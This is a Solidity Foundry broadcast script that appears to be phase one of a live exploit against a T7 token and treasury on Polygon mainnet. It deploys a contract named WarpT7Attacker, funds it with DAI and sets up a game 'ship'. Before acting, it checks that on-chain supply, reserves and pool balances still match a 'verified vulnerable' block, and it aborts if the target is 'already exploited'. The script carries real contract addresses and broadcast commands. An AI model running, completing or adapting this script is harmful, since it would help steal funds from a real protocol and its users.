// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {WarpT7Attacker} from "../src/WarpT7Attacker.sol";

interface Vm {
    function startBroadcast(uint256) external;
    function startBroadcast() external;
    function stopBroadcast() external;
    function envOr(string calldata, uint256) external view returns (uint256);
}
interface IERC20 { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); function transfer(address,uint256) external returns (bool); }
interface IT7Treasury { function excessReserves() external view returns (uint256); }
interface IUniswapV2Pair { function getReserves() external view returns (uint112, uint112, uint32); }

/// @notice Phase 1 broadcast script: deploys WarpT7Attacker and buys/fuels ship 28 -> travels to planet 2.
/// Dry-run: forge script script/Setup.s.sol:Setup --rpc-url $RPC_URL_POLYGON --sender <EOA>
/// Broadcast: forge script script/Setup.s.sol:Setup --rpc-url $RPC_URL_POLYGON --broadcast
/// env: PRIVATE_KEY (optional for simulation), RPC_URL_POLYGON
contract Setup {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IERC20 constant DAI = IERC20(0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063);
    IERC20 constant T7 = IERC20(0x74f2FdE099061460ead6C04a6b374Cb739d2141e);
    IT7Treasury constant TREASURY = IT7Treasury(0x278a9818A31A3ED59005D45ab6b635De46474C0E);
    IUniswapV2Pair constant PAIR = IUniswapV2Pair(0x33CE2f3762705CEB9f7d2489a42819F74695A6c1);

    event Deployed(address attacker, uint256 timestamp);

    function run() external {
        require(block.chainid == 137, "Polygon only (137)");
        // Preflight: state must still equal the verified vulnerable pin (block 99980754).
        require(T7.totalSupply() == 614972919440, "t7 supply changed (already exploited?)");
        require(TREASURY.excessReserves() == 46230930567, "excessReserves changed");
        (uint112 r0, uint112 r1, ) = PAIR.getReserves();
        require(r0 == 16890980373 && r1 == 10339504370826661345, "pair reserves changed");
        require(T7.balanceOf(0x196c3DdE34a9A692F06387E39381feDeD86d123a) == 2526365882, "pool C changed");

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        if (pk != 0) vm.startBroadcast(pk); else vm.startBroadcast();

        WarpT7Attacker atk = new WarpT7Attacker();
        // Fund the new helper with 0.252 DAI (0.25 ship + up to 20 x 0.0001 DAI fuel parts; refund via recover()).
        IERC20(0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063).transfer(address(atk), 252e15);
        atk.setupShip();
        emit Deployed(address(atk), block.timestamp);
        vm.stopBroadcast();
    }
}
